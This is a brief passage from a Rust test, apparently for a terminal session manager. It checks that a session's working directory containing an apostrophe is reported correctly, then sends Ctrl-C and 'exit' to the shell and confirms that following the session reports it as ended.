    assert_eq!(cwd_of(&m, &docs), Some(root.join("src/it's here")));
    // Its shell exited: nothing to follow.
    m.write(&docs, b"\x03exit\n").unwrap();
    eventually("exited", Duration::from_secs(5), || {
        follow(&m, &root, "p", Path::new("src")).ok() == Some(Follow::Ended)
    });
    m.kill_all();
}
